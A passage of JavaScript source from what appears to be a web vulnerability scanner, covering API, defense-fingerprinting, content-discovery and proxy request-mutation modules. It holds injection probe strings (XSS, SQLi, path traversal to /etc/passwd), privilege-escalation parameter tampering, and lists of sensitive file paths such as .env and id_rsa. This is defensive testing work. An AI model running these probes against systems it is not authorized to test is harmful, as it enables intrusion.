    // A GraphQL error can mention __schema without returning a schema. Require
    // a real data payload with the introspection key, not an error message.
    const graphqlIntrospection = graphql.response.status === 200
      && !isSpaFallback(graphql, baseline)
      && /"data"\s*:\s*\{/.test(graphqlBody)
      && /"__schema"\s*:/.test(graphqlBody)
      && !/"errors"\s*:/.test(graphqlBody);
    if (graphqlIntrospection) {
      findings.push(finding("web.api.graphql.introspection", "GraphQL introspection is enabled", "medium", "The GraphQL endpoint returned its schema to an unauthenticated or low-privilege caller. The schema reveals queries, mutations, and types.", "Disable introspection in production and enforce authorization on every resolver.", evidence(new URL("/graphql", target.origin).href, "POST /graphql", truncate(redact(graphql.body), 800), "The introspection query returned the schema."), { wstg: ["WSTG-APIT-01"], owasp: ["A05"], cwe: ["CWE-200"], confidence: "high" }));
    }
  } catch { /* ignore */ }
  const seedApiPaths = [
    "/api", "/rest", "/api/v1", "/api/v2",
    "/api/users", "/api/accounts", "/api/profile", "/api/me",
    "/api/orders", "/api/baskets", "/api/carts", "/api/products", "/api/items",
    "/api/addresses", "/api/cards", "/api/feedbacks", "/api/reviews", "/api/comments",
    "/api/admin", "/api/settings", "/api/config", "/api/health", "/api/status",
    "/rest/user", "/rest/users", "/rest/products", "/rest/orders", "/rest/admin",
  ];
  const discoveredApiPaths = await discoverOpenApiPaths(ctx);
  const apiPaths = [...new Set([...seedApiPaths, ...discoveredApiPaths])].slice(0, 40);
  const seenApiPaths = new Set();
  for (const path of apiPaths) {
    const normalizedPath = path.toLowerCase();
    if (seenApiPaths.has(normalizedPath)) continue;
    seenApiPaths.add(normalizedPath);
    try {
      const result = await request(new URL(path, target.origin).href, { ...ctx, headers, follow: 3 });
      if (result.response.status !== 200 || isSpaFallback(result, baseline)) continue;
      if (!/^\s*[\[{]/.test(result.body.trim())) continue;
      observations.push({ type: "api.path", path, status: 200, excerpt: truncate(result.body, 300) });
      if (jsonLooksSensitive(result.body)) {
        findings.push(finding(`web.api.data.${path.replace(/[^a-z0-9]+/gi, ".")}`, `API endpoint exposes sensitive fields: ${path}`, "high", "The API response contains password, token, role, email, address, or card fields. Excessive data exposure can leak account and authorization information.", "Return only the fields the caller needs and enforce field-level authorization.", evidence(new URL(path, target.origin).href, `GET ${path}`, truncate(redact(result.body), 800), "Sensitive fields were returned."), { wstg: ["WSTG-APIT-02"], owasp: ["A01", "A03"], cwe: ["CWE-213"], confidence: "medium" }));
      }
    } catch { /* ignore */ }
  }
  for (const path of apiPaths.slice(0, 3)) {
    const url = new URL(path, target.origin).href;
    try {
      const statuses = [];
      for (let attempt = 0; attempt < 5; attempt += 1) {
        const result = await request(url, { ...ctx, headers, follow: 0 });
        statuses.push(result.response.status);
      }
      const ok = statuses.filter((status) => status >= 200 && status < 300).length;
      if (!statuses.some((status) => status === 429 || status === 503) && ok >= 4) {
        findings.push(finding(`web.api.ratelimit.${path.replace(/[^a-z0-9]+/gi, ".")}`, `API endpoint does not rate limit repeated requests: ${path}`, "medium", "Five identical requests returned successful responses without a 429 or 503. The endpoint may be brute-forced or abused at scale.", "Add per-account and per-IP rate limits with a 429 response.", evidence(url, `GET ${path} x5`, `statuses: ${statuses.join(", ")}`, "Repeated requests were not rate limited."), { wstg: ["WSTG-ATHN-03"], owasp: ["A04"], cwe: ["CWE-307"], confidence: "medium" }));
      }
    } catch { /* ignore */ }
    try {
      const original = await request(url, { ...ctx, headers, follow: 0 });
      if (original.response.status !== 200 || isSpaFallback(original, baseline) || !/^\s*[\[{]/.test(original.body.trim())) continue;
      const tampered = new URL(url);
      tampered.searchParams.set("role", "admin");
      tampered.searchParams.set("is_admin", "true");
      tampered.searchParams.set("admin", "1");
      tampered.searchParams.set("verified", "true");
      tampered.searchParams.set("owner_id", "1");
      const changed = await request(tampered.href, { ...ctx, headers, follow: 0 });
      if (changed.response.status === 200 && changed.body !== original.body) {
        findings.push(finding(`web.api.mass_assignment.${path.replace(/[^a-z0-9]+/gi, ".")}`, `API endpoint may allow mass assignment: ${path}`, "high", "Adding privileged query fields changed the JSON response. The server may bind attacker-controlled fields to protected properties.", "Bind only allowlisted fields and reject unknown or privileged properties.", evidence(tampered.href, `GET ${path} with privileged fields`, truncate(redact(changed.body), 800), "The privileged query changed the response."), { wstg: ["WSTG-BUSL-01"], owasp: ["A01", "A04"], cwe: ["CWE-915"], confidence: "medium" }));
      }
    } catch { /* ignore */ }
  }
  try {
    const authUrl = new URL(target.href);
    if (/\/authorize|\/oauth|\/connect/i.test(authUrl.pathname) || authUrl.searchParams.has("redirect_uri")) {
      if (!authUrl.searchParams.get("state")) {
        findings.push(finding("web.api.oauth.state", "OAuth authorization request is missing state", "medium", "The authorization request does not include a state parameter. The flow may be vulnerable to CSRF or code injection.", "Generate a cryptographically random state value and validate it on the callback.", evidence(target.href, "GET authorization URL", "state parameter is absent.", "The OAuth request had no state."), { wstg: ["WSTG-ATHN-05"], owasp: ["A07"], cwe: ["CWE-352"], confidence: "medium" }));
      }
      if (!authUrl.searchParams.get("code_challenge")) {
        findings.push(finding("web.api.oauth.pkce", "OAuth authorization request is missing PKCE", "medium", "The authorization request does not use PKCE. Public clients are more exposed to authorization-code interception.", "Use PKCE with S256 for every authorization-code flow.", evidence(target.href, "GET authorization URL", "code_challenge parameter is absent.", "The OAuth request had no PKCE."), { wstg: ["WSTG-ATHN-05"], owasp: ["A07"], cwe: ["CWE-287"], confidence: "medium" }));
      }
      if (authUrl.searchParams.has("redirect_uri")) {
        const tampered = new URL(authUrl.toString());
        tampered.searchParams.set("redirect_uri", "https://example.invalid/callback");
        const result = await request(tampered.href, { ...ctx, headers, follow: 0 });
        const location = result.response.headers.get("location") || "";
        if (/example\.invalid/i.test(location)) {
          findings.push(finding("web.api.oauth.redirect", "OAuth redirect URI accepts an arbitrary destination", "high", "The authorization endpoint redirected to an attacker-controlled redirect_uri. An attacker may steal authorization codes or tokens.", "Allowlist exact redirect URIs and reject any unregistered destination.", evidence(tampered.href, "GET authorization URL with attacker redirect_uri", `Location: ${location}`, "The redirect left the registered URI."), { wstg: ["WSTG-ATHN-05"], owasp: ["A07"], cwe: ["CWE-601"], confidence: "high" }));
        }
      }
    }
  } catch { /* ignore */ }
  try {
    const pentest = await runApiPentest(ctx);
    observations.push(...pentest.observations);
    findings.push(...pentest.findings);
  } catch (error) {
    observations.push({ type: "api.pentest.error", detail: truncate(error?.message || error, 300) });
  }
  return { status: completionStatus(findings), reason: `Checked API documentation, GraphQL, rate limiting, mass assignment, OAuth parameters, ${apiPaths.length} API paths, login SQLi, search SQLi, and FTP exposure.`, observations, findings };
}

async function runDefenses(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  let page;
  try {
    page = await fetchText(target.href, ctx);
  } catch (error) {
    return { status: "failed", reason: `The target was not reachable: ${truncate(error?.message || error, 300)}`, observations, findings };
  }
  const headers = headerMap(page.response.headers);
  const cookies = typeof page.response.headers.getSetCookie === "function" ? page.response.headers.getSetCookie() : [];
  const fingerprint = fingerprintDefenses(headers, cookies);
  observations.push({
    type: "defenses.fingerprint",
    waf: fingerprint.waf,
    cdn: fingerprint.cdn,
    server: fingerprint.server,
    headers: fingerprint.headers,
    cookies: fingerprint.cookies,
    rate_limit_headers: fingerprint.rate_limit_headers,
  });

  // Send three low-impact suspicious probes. A defense layer commonly rejects
  // these with a challenge page while the application itself would answer.
  const probes = [
    { id: "xss", value: "<script>alert(1)</script>" },
    { id: "sqli", value: "' OR '1'='1" },
    { id: "traversal", value: "../../../../etc/passwd" },
  ];
  let blockSignal = null;
  let blockProbe = null;
  for (const probe of probes) {
    let url;
    try {
      url = new URL(target.href);
      url.searchParams.set("helioscan_probe", probe.value);
    } catch {
      break;
    }
    try {
      const result = await request(url.href, { ...ctx, follow: 0 });
      const probeHeaders = headerMap(result.response.headers);
      const signal = defenseBlockSignal(result.response.status, result.body, probeHeaders);
      observations.push({
        type: "defenses.probe",
        probe: probe.id,
        status: result.response.status,
        signal,
        length: result.body.length,
      });
      if (signal) {
        blockSignal = signal;
        blockProbe = probe.id;
        break;
      }
    } catch (error) {
      observations.push({ type: "defenses.probe", probe: probe.id, error: truncate(error?.message || error, 300) });
    }
  }

  // A short burst checks for a per-client rate limiter without attempting to
  // exhaust any shared resource. Skip the burst when a WAF or challenge is
  // already visible so this module does not trip a block for later modules.
  const products = [...new Set([...fingerprint.waf, ...fingerprint.cdn])];
  const statuses = [];
  let limited = null;
  const burst = products.length || blockSignal ? 0 : 4;
  for (let attempt = 0; attempt < burst; attempt += 1) {
    try {
      const result = await request(target.href, { ...ctx, follow: 0 });
      statuses.push(result.response.status);
      const probeHeaders = headerMap(result.response.headers);
      if ([429, 503].includes(result.response.status) || probeHeaders["retry-after"]) {
        limited = {
          status: result.response.status,
          retry_after: probeHeaders["retry-after"] || null,
          after: attempt + 1,
        };
        break;
      }
    } catch (error) {
      statuses.push(`error:${truncate(error?.message || error, 120)}`);
      break;
    }
    await sleep(150);
  }
  observations.push({
    type: "defenses.rate_limit",
    sampled: statuses.length,
    statuses,
    limited: Boolean(limited),
    ...(burst ? {} : { skipped: "A WAF or challenge was already observed; the rate-limit burst was skipped." }),
    ...(limited || {}),
  });

  const required = ["content-security-policy", "strict-transport-security", "x-content-type-options", "x-frame-options", "referrer-policy", "permissions-policy"];
  const present = required.filter((name) => headers[name]);
  const missing = required.filter((name) => !headers[name]);
  observations.push({ type: "defenses.security_headers", present, missing });

  const parts = [];
  if (products.length) parts.push(products.join(", "));
  if (blockSignal) parts.push(`blocked a ${blockProbe} probe (${blockSignal})`);
  if (limited) parts.push(`rate limited after ${limited.after} request(s)`);
  if (present.length) parts.push(`${present.length}/${required.length} hardening headers`);
  observations.push({
    type: "defenses.summary",
    products,
    waf: fingerprint.waf,
    cdn: fingerprint.cdn,
    blocked: Boolean(blockSignal),
    block_signal: blockSignal,
    rate_limited: Boolean(limited),
    security_headers_present: present,
    security_headers_missing: missing,
    note: products.length || blockSignal || limited
      ? "Defense controls were observed. A blocked probe is not evidence that the application is safe; treat blocked classes as untested and validate manually."
      : "No WAF, CDN, bot-management, or rate-limiting signature was observed. Absence of a defense layer is not a vulnerability by itself.",
  });

  return {
    status: "not_reproduced",
    reason: parts.length
      ? `Application defenses: ${parts.join("; ")}. No vulnerability is asserted by this module.`
      : "No WAF, CDN, bot-management, or rate-limiting signature was observed.",
    observations,
    findings,
  };
}

async function runExposure(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const wordlist = "/app/wordlists/common.txt";
  const baseline = await baselineFor(ctx);
  if (!baseline) {
    return { status: "failed", reason: "The target was not reachable; content discovery did not run.", observations, findings };
  }
  const ffuf = await runTool("ffuf", ["-u", `${target.origin}/FUZZ`, "-w", wordlist, "-mc", "200,204,301,302,307,401,403", "-t", "20", "-timeout", "5", "-s", "-of", "json", "-o", "/tmp/ffuf.json"], { timeoutMs: 90000 });
  if (ffuf.ok) {
    try {
      const parsed = JSON.parse(await (await import("node:fs/promises")).readFile("/tmp/ffuf.json", "utf8"));
      const seen = new Set();
      for (const result of (parsed.results || []).slice(0, 80)) {
        const path = `/${String(result.input?.FUZZ || result.url || "").replace(/^.*?\//, "")}`;
        if (seen.has(path)) continue;
        seen.add(path);
        observations.push({ type: "exposure.ffuf", path, status: result.status, length: result.length });
        // ffuf sees the SPA shell for unknown routes. Fetch the path and only
        // report it when it returns a real resource, not the application HTML.
        let verified;
        try {
          verified = await request(`${target.origin}${path}`, { ...ctx, follow: 3 });
        } catch {
          continue;
        }
        if (verified.response.status !== 200 || isSpaFallback(verified, baseline)) continue;
        const sensitivePath = /(^|\/)(\.env|\.git|\.svn|\.htaccess|\.htpasswd|backup|backups|db\.sqlite|database\.sqlite|data\.db|package-lock\.json|yarn\.lock|Dockerfile|docker-compose\.yml|config|config\.json|config\.yml|config\.php|web\.config|phpinfo|metrics|actuator|server-status|server-info|ftp|api-docs|swagger|openapi|graphql|admin|administrator|id_rsa|id_dsa|credentials|secrets)(\/|$)/i.test(path);
        if (!sensitivePath) continue;
        if (!looksLikeExposedFile(path, verified) && !looksLikeApiDoc(path, verified)) continue;
        const critical = /\.env|\.git|backup|db\.sqlite|database\.sqlite|package-lock|docker-compose|Dockerfile/i.test(path);
        const severity = critical ? "critical" : /ftp|metrics|api-docs/i.test(path) ? "medium" : "low";
        findings.push(finding(`web.exposure.${path.replace(/[^a-z0-9]+/gi, ".")}`, `Content discovery found ${path}`, severity, `The path ${path} returned a real resource (HTTP ${verified.response.status}) rather than the application shell. Exposed files or endpoints can reveal secrets, source, metrics, or administrative functionality.`, "Remove the resource from production or require authentication and restrict access.", evidence(`${target.origin}${path}`, `GET ${path}`, `HTTP ${verified.response.status}, ${verified.body.length || 0} bytes`, "The path was discovered and verified."), { wstg: ["WSTG-CONF-04", "WSTG-INFO-06"], owasp: ["A05", "A06"], cwe: ["CWE-200"], confidence: "high" }));
      }
    } catch { /* ignore parse */ }
  } else {
    observations.push({ type: "exposure.ffuf", skipped: true, reason: ffuf.code === "ENOENT" ? "ffuf is not installed." : truncate(ffuf.stderr, 500) });
  }
  const nuclei = await runTool("nuclei", ["-u", target.href, "-jsonl", "-severity", "low,medium,high,critical", "-rate-limit", "100", "-concurrency", "25", "-timeout", "5", "-t", "http/exposures/configs/", "-duc"], { timeoutMs: 90000 });
  if (nuclei.ok) {
    for (const line of String(nuclei.stdout || "").split(/\r?\n/).filter(Boolean).slice(0, 100)) {
      try {
        const item = JSON.parse(line);
        const info = item.info || {};
        const matched = item["matched-at"] || item.host || target.href;
        let matchedPath = null;
        try { matchedPath = new URL(matched).pathname; } catch { /* ignore */ }
        const canonical = matchedPath && /metrics|api-docs|ftp|\.env|\.git|backup|swagger|openapi|graphql|actuator|server-status/i.test(matchedPath)
          ? `web.exposure.${matchedPath.replace(/[^a-z0-9]+/gi, ".")}`
          : `web.nuclei.${item.templateID || crypto.randomUUID()}`;
        observations.push({ type: "exposure.nuclei", template: item.templateID, name: info.name, severity: info.severity, matched });
        findings.push(finding(canonical, `Nuclei: ${info.name || item.templateID}`, ["critical", "high", "medium", "low"].includes(info.severity) ? info.severity : "low", truncate(info.description || "A DAST template matched the target.", 800), "Review the matched template and remediate the underlying issue.", evidence(matched, `Nuclei template ${item.templateID}`, truncate(redact(matched), 800), "A Nuclei template matched."), { wstg: ["WSTG-CONF-04"], owasp: ["A05", "A06"], cwe: ["CWE-200"], confidence: "medium" }));
      } catch { /* ignore */ }
    }
  } else {
    observations.push({ type: "exposure.nuclei", skipped: true, reason: nuclei.code === "ENOENT" ? "nuclei is not installed." : truncate(nuclei.stderr, 500) });
  }
  return { status: completionStatus(findings), reason: `Content discovery and Nuclei completed (ffuf ${ffuf.ok ? "ok" : "skipped"}, nuclei ${nuclei.ok ? "ok" : "skipped"}).`, observations, findings };
}

async function runComponents(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const page = await fetchText(target.href, ctx);
  const scripts = htmlScripts(page.body, target.href);
  const external = scripts.filter((script) => !script.src.startsWith(target.origin));
  for (const script of scripts.slice(0, 20)) {
    const tag = script.tag || "";
    if (!/integrity=/i.test(tag) && external.some((item) => item.src === script.src)) {
      findings.push(finding(`web.components.sri.${script.src.replace(/[^a-z0-9]+/gi, ".")}`, "Third-party script lacks Subresource Integrity", "low", `The external script ${script.src} has no integrity attribute. A compromised CDN can modify it.`, "Add SRI hashes to third-party scripts or self-host them.", evidence(script.src, `GET ${script.src}`, tag, "The script tag had no integrity attribute."), { wstg: ["WSTG-CLNT-11"], owasp: ["A08"], cwe: ["CWE-353"], confidence: "medium" }));
    }
  }
  const text = `${page.body}`;
  const jquery = text.match(/jquery[.-]?([0-9]+\.[0-9]+\.[0-9]+)/i)?.[1];
  const angular = text.match(/angular[.-]?([0-9]+\.[0-9]+\.[0-9]+)/i)?.[1];
  if (jquery && Number(jquery.split(".")[0]) < 3) {
    findings.push(finding("web.components.jquery", `Outdated jQuery ${jquery}`, "medium", "The page loads an old jQuery major version with known DOM XSS and prototype issues.", "Upgrade jQuery to a current release and review plugin compatibility.", evidence(target.href, "GET /", `jQuery ${jquery}`, "An outdated jQuery version was referenced."), { wstg: ["WSTG-INFO-07"], owasp: ["A06"], cwe: ["CWE-1104"], confidence: "medium" }));
  }
  observations.push({ type: "components.scripts", count: scripts.length, external: external.length, jquery, angular });
  return { status: completionStatus(findings), reason: `Inspected ${scripts.length} script(s), ${external.length} external.`, observations, findings };
}


function urlPath(value) {
  try { return new URL(value).pathname; } catch { return String(value || ""); }
}

function proxyHeaders(raw = {}) {
  const headers = {};
  for (const [name, value] of Object.entries(raw || {})) {
    if (/^(host|content-length|connection|accept-encoding|transfer-encoding)$/i.test(name)) continue;
    headers[name] = value;
  }
  return headers;
}

async function captureProxyTraffic(ctx) {
  const records = [];
  const seen = new Set();
  const add = (record) => {
    const key = `${record.method} ${record.url} ${record.body || ""}`;
    if (seen.has(key)) return;
    seen.add(key);
    records.push(record);
  };
  let browser;
  try {
    browser = await chromium.launch({ headless: true, timeout: 30000, args: ["--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu"] });
    const context = await browser.newContext({ ignoreHTTPSErrors: true, extraHTTPHeaders: ctx.authHeaders || {} });
    const seeded = ctx.jar.get(ctx.target.hostname);
    if (seeded && seeded.size) {
      await context.addCookies([...seeded.entries()].map(([name, value]) => ({ name, value, domain: ctx.target.hostname, path: "/" }))).catch(() => null);
    }
    const page = await context.newPage();
    page.on("request", (request) => {
      try {
        const url = new URL(request.url());
        if (url.origin !== ctx.target.origin) return;
        if (!["xhr", "fetch", "document", "form"].includes(request.resourceType())) return;
        add({
          method: request.method(),
          url: request.url(),
          headers: proxyHeaders(request.headers()),
          body: request.postData() || null,
          baseline_status: null,
          baseline_body: "",
        });
      } catch { /* ignore malformed requests */ }
    });
    await page.goto(ctx.target.href, { waitUntil: "networkidle", timeout: 20000 }).catch(() => null);
    await page.waitForTimeout(1500);
    const links = await page.$$eval("a[href]", (anchors) => anchors.map((anchor) => anchor.href)).catch(() => []);
    const crawl = [...new Set(links)]
      .filter((link) => { try { return new URL(link).origin === ctx.target.origin; } catch { return false; } })
      .filter((link) => !/logout|setup\.php|phpmyadmin|phpinfo/i.test(link))
      .slice(0, 18);
    for (const link of crawl) {
      await page.goto(link, { waitUntil: "domcontentloaded", timeout: 12000 }).catch(() => null);
      await page.waitForTimeout(350);
    }
  } catch { /* capture is best-effort */ } finally {
    await browser?.close().catch(() => null);
  }
  for (const hint of Array.isArray(ctx.staticHints) ? ctx.staticHints.slice(0, 20) : []) {
    try {
      const url = new URL(hint.absolute_url || hint.path, ctx.target.href);
      if (url.origin !== ctx.target.origin) continue;
      add({
        method: String(hint.method || "GET").toUpperCase(),
        url: url.href,
        headers: {},
        body: null,
        baseline_status: null,
        baseline_body: "",
      });
    } catch { /* ignore malformed hints */ }
  }
  return records.slice(0, 24);
}

function proxySetPath(value, path, replacement) {
  let current = value;
  for (let index = 0; index < path.length - 1; index += 1) current = current?.[path[index]];
  if (current) current[path[path.length - 1]] = replacement;
}

function proxyInputs(record) {
  const inputs = [];
  const url = new URL(record.url);
  for (const name of [...url.searchParams.keys()]) {
    inputs.push({
      location: "query",
      name,
      apply: (payload) => {
        const next = new URL(record.url);
        next.searchParams.set(name, payload);
        return { ...record, url: next.href };
      },
    });
  }
  const contentType = String(record.headers?.["content-type"] || record.headers?.["Content-Type"] || "");
  if (/json/i.test(contentType) && record.body) {
    let data;
    try { data = JSON.parse(record.body); } catch { data = null; }
    const walk = (value, path) => {
      if (Array.isArray(value)) {
        value.forEach((item, index) => walk(item, [...path, index]));
        return;
      }
      if (value && typeof value === "object") {
        for (const [key, item] of Object.entries(value)) {
          if (item && typeof item === "object") walk(item, [...path, key]);
          else if (["string", "number", "boolean"].includes(typeof item)) {
            inputs.push({
              location: "json",
              name: [...path, key].join("."),
              apply: (payload) => {
                const clone = JSON.parse(record.body);
                proxySetPath(clone, [...path, key], payload);
                return { ...record, body: JSON.stringify(clone), headers: { ...record.headers, "content-type": "application/json" } };
              },
            });
          }
        }
      }
    };
    if (data && typeof data === "object") walk(data, []);
  }
  if (/x-www-form-urlencoded/i.test(contentType) && record.body) {
    const params = new URLSearchParams(record.body);
    for (const name of [...params.keys()]) {
      inputs.push({
        location: "form",
        name,
        apply: (payload) => {
          const next = new URLSearchParams(record.body);
          next.set(name, payload);
          return { ...record, body: next.toString(), headers: { ...record.headers, "content-type": "application/x-www-form-urlencoded" } };
        },
      });
    }
  }
  for (const name of ["user-agent", "referer", "x-forwarded-for", "x-original-url"]) {
    if (!record.headers?.[name]) continue;
    inputs.push({
      location: "header",
      name,
      apply: (payload) => ({ ...record, headers: { ...record.headers, [name]: payload } }),
    });
  }
  const cookieHeader = record.headers?.cookie || record.headers?.Cookie;
  if (cookieHeader) {
    for (const part of String(cookieHeader).split(";")) {
      const name = part.split("=")[0]?.trim();
      if (!name) continue;
      inputs.push({
        location: "cookie",
        name,
        apply: (payload) => {
          const next = String(cookieHeader).split(";").map((item) => {
            const key = item.split("=")[0]?.trim();
            return key === name ? `${name}=${payload}` : item.trim();
          }).join("; ");
          return { ...record, headers: { ...record.headers, cookie: next } };
        },
      });
    }
  }
  return inputs.slice(0, 10);
}

async function sendProxyRequest(ctx, record) {
  const started = Date.now();
  const result = await request(record.url, {
    ...ctx,
    method: record.method,
    headers: { ...(ctx.authHeaders || {}), ...(record.headers || {}) },
    body: ["GET", "HEAD"].includes(String(record.method || "GET").toUpperCase()) ? null : record.body,
    follow: 0,
  });
  return {
    ...result,
    duration_ms: Date.now() - started,
    request_url: record.url,
    request_method: record.method,
    request_body: record.body,
  };
}

async function runProxyInput(ctx) {
  const observations = [];
  const findings = [];
  const marker = `px${crypto.randomBytes(4).toString("hex")}`;
  const payloads = buildPayloads(marker, null);
  const records = await captureProxyTraffic(ctx);
  const addFinding = (key, title, severity, impact, recommendation, result, claim, extra = {}) => {
    if (findings.some((item) => item.key === key)) return;
    findings.push(finding(key, title, severity, impact, recommendation, inputEvidence(result, claim), {
      wstg: extra.wstg || ["WSTG-INPV-01"],
      owasp: extra.owasp || ["A03"],
      cwe: extra.cwe || ["CWE-74"],
      confidence: extra.confidence || "medium",
      proof_of_concept: extra.proof_of_concept || null,
    }));
  };
  for (const record of records) {
    if (ctx.signal?.aborted) break;
    let baseline;
    try { baseline = await sendProxyRequest(ctx, record); } catch { continue; }
    const inputs = proxyInputs(record);
    const requestObservation = {
      type: "proxy.request",
      method: record.method,
      url: record.url,
      status: baseline.response?.status || null,
      inputs: inputs.map((input) => `${input.location}:${input.name}`),
      has_cookies: Boolean(record.headers?.cookie || record.headers?.Cookie),
      has_authorization: Boolean(record.headers?.authorization || record.headers?.Authorization),
      sensitive: inputs.filter((input) => /token|auth|session|cookie|password|secret|api.?key|credential/i.test(input.name)).map((input) => `${input.location}:${input.name}`),
      mutations: [],
    };
    observations.push(requestObservation);
    for (const input of inputs) {
      if (ctx.signal?.aborted) break;
      const candidates = input.location === "header"
        ? [payloads.xss[0], payloads.sqli[0], payloads.crlf[0]]
        : input.location === "cookie"
          ? [payloads.sqli[0], payloads.xss[0]]
          : [payloads.sqli[0], payloads.sqli[4], payloads.xss[0], payloads.traversal[0], payloads.command[0], payloads.ssti[0], payloads.nosql[0], payloads.ldap[0], payloads.xpath[0], payloads.crlf[0]];
      for (const payload of candidates.slice(0, 6)) {
        if (ctx.signal?.aborted) break;
        let result;
        try {
          result = await sendProxyRequest(ctx, input.apply(payload));
        } catch { continue; }
        const body = String(result.body || "");
        const headerText = [...result.response.headers.entries()].map(([name, value]) => `${name}: ${value}`).join("\n");
        const sql = looksLikeSqlError(body) && !looksLikeSqlError(baseline.body || "");
        const xss = responseIsMarkup(result) && looksLikeReflection(body, payload) && !looksLikeReflection(baseline.body || "", payload);
        const traversal = looksLikeTraversal(body) && !looksLikeTraversal(baseline.body || "");
        const command = looksLikeCommand(body) && !looksLikeCommand(baseline.body || "");
        const ssti = looksLikeSsti(body) && !looksLikeSsti(baseline.body || "");
        const nosql = looksLikeNosql(body) && !looksLikeNosql(baseline.body || "");
        const ldap = looksLikeLdap(body) && !looksLikeLdap(baseline.body || "");
        const xpath = looksLikeXpath(body) && !looksLikeXpath(baseline.body || "");
        const lfi = looksLikeLfi(body) && !looksLikeLfi(baseline.body || "");
        const crlf = looksLikeCrlf(headerText, body) && !looksLikeCrlf(headerText, baseline.body || "");
        const signal = sql ? "sqli" : xss ? "xss" : traversal ? "traversal" : command ? "command" : ssti ? "ssti" : nosql ? "nosql" : ldap ? "ldap" : xpath ? "xpath" : lfi ? "lfi" : crlf ? "crlf" : null;
        if (requestObservation.mutations.length < 60) requestObservation.mutations.push({ location: input.location, name: input.name, payload, status: result.response.status, signal });
        if (!signal) continue;
        const title = {
          sqli: "SQL injection", xss: "Reflected XSS", traversal: "Path traversal", command: "Command injection",
          ssti: "Server-side template injection", nosql: "NoSQL injection", ldap: "LDAP injection",
          xpath: "XPath injection", lfi: "Local file inclusion", crlf: "CRLF injection",
        }[signal] || "Request mutation";
        addFinding(`web.proxy.${signal}.${input.location}.${input.name.replace(/[^a-z0-9]+/gi, ".")}`, `${title} in ${input.name} (${input.location})`, signal === "command" ? "critical" : "high",
          `A mutated ${input.location} value in ${record.method} ${urlPath(record.url)} changed the response in a way that proves ${title.toLowerCase()}.`,
          "Validate and encode every request input and use parameterized queries or safe APIs for the affected sink.",
          result, "The mutated request produced a distinct vulnerable response.", {
            wstg: ["WSTG-INPV-01"], owasp: ["A03"], cwe: signal === "sqli" ? ["CWE-89"] : ["CWE-74"], confidence: "high",
            proof_of_concept: {
              type: "http", title: `Replay the mutated ${input.name} request`, language: "bash",
              code: `curl -i -X ${record.method} '${record.url}'${record.body ? ` \\\n  -H 'Content-Type: ${record.headers?.["content-type"] || "application/x-www-form-urlencoded"}' \\\n  --data '${input.apply(payload).body}'` : ""}`,
              expected_vulnerable: "The response contains the injection signal on the mutated request and not on the baseline.",
              expected_fixed: "The mutated value is rejected or handled as data.",
              safety: "read_only", status: "executed", confidence: "high",
              preconditions: ["Use an authorized test account or session."],
              steps: [`Send the request with ${input.name} set to the payload.`, "Compare with the baseline response."],
            },
          });
        observations.push({ type: "proxy.finding", location: input.location, name: input.name, payload, signal, status: result.response.status });
        break;
      }
    }
  }
  return {
    status: findings.length ? "confirmed" : "not_reproduced",
    reason: records.length
      ? `Captured ${records.length} request(s) and mutated query, form, JSON, header, and cookie inputs.${findings.length ? ` ${findings.length} mutation(s) changed the response.` : " No mutation produced a distinct signal."}`
      : "No same-origin requests were captured for proxy mutation.",
    observations,
    findings,
  };
}

const MODULES = {
  info: { label: "Information gathering", safety: "read_only", run: runInfo },
  config: { label: "Configuration and deployment", safety: "read_only", run: runConfig },
  error: { label: "Error handling", safety: "read_only", run: runError },
  tls: { label: "Cryptography and transport", safety: "read_only", run: runTls },
  auth: { label: "Authentication", safety: "read_only", run: runAuth },
  identity: { label: "Identity management", safety: "read_only", run: runIdentity },
  session: { label: "Session management", safety: "read_only", run: runSession },
  access: { label: "Authorization", safety: "read_only", run: runAccess },
  input: { label: "Input validation", safety: "read_only", run: runInput },
  business: { label: "Business logic", safety: "state_changing", run: runBusiness },
  client: { label: "Client-side testing", safety: "read_only", run: runClient },
  api: { label: "API testing", safety: "read_only", run: runApi },
  defenses: { label: "Application defenses", safety: "read_only", run: runDefenses },
  exposure: { label: "Content discovery and DAST", safety: "read_only", run: runExposure },
  components: { label: "Components and supply chain", safety: "read_only", run: runComponents },
  proxy: { label: "Proxy request mutation", safety: "read_only", run: runProxyInput },
};

export async function runWebSuite({ target, modules = [], auth = {}, allowStateChanging = false, allowedHosts = [], maxRequests = DEFAULT_BUDGET, staticHints = [], signal = null, onProgress = () => {} } = {}) {
  const started = Date.now();
  let targetUrl;
  try {
    targetUrl = new URL(target);
  } catch {
    throw new Error("A valid http(s) target URL is required.");
  }
  if (!["http:", "https:"].includes(targetUrl.protocol)) throw new Error("Target must use http or https.");
  const requestBudget = Math.max(1, Math.min(2000, Number(maxRequests) || DEFAULT_BUDGET));
  const ctx = {
    target: targetUrl,
    auth: auth && typeof auth === "object" ? auth : {},
    allowStateChanging: Boolean(allowStateChanging),
    allowedHosts: Array.isArray(allowedHosts) ? allowedHosts : [],
    jar: new Map(),
    authHeaders: {},
    authToken: null,
    loggedIn: false,
    maxRequests: requestBudget,
    budget: { max: requestBudget, used: 0 },
    staticHints: Array.isArray(staticHints) ? staticHints : [],
    signal,
    requests: 0,
  };
  seedAuth(ctx);
  const requested = (Array.isArray(modules) && modules.length ? modules : Object.keys(MODULES))
    .map((entry) => (typeof entry === "string" ? entry : entry?.id))
    .filter(Boolean);
  const results = [];
  for (const id of requested) {
    const definition = MODULES[id];
    if (!definition) continue;
    if (signal?.aborted) {
      results.push({ id, label: definition.label, status: "cancelled", reason: "Verification cancelled.", observations: [], findings: [] });
      break;
    }
    if (definition.safety === "state_changing" && !allowStateChanging) {
      results.push({ id, label: definition.label, status: "skipped", reason: "State-changing module blocked; enable state-changing testing explicitly.", observations: [], findings: [] });
      continue;
    }
    onProgress({ id, label: definition.label, status: "running" });
    try {
      if (id !== "auth") await ensureLogin(ctx);
      const result = await definition.run(ctx);
      if (Array.isArray(result.findings)) {
        const byKey = new Map();
        const rank = { low: 1, medium: 2, high: 3, critical: 4 };
        for (const item of result.findings) {
          const existing = byKey.get(item.key);
          if (!existing) {
            byKey.set(item.key, item);
            continue;
          }
          existing.evidence = [...(existing.evidence || []), ...(item.evidence || [])];
          if ((rank[item.severity] || 0) > (rank[existing.severity] || 0)) existing.severity = item.severity;
          if (!existing.proof_of_concept && item.proof_of_concept) existing.proof_of_concept = item.proof_of_concept;
        }
        result.findings = [...byKey.values()];
      }
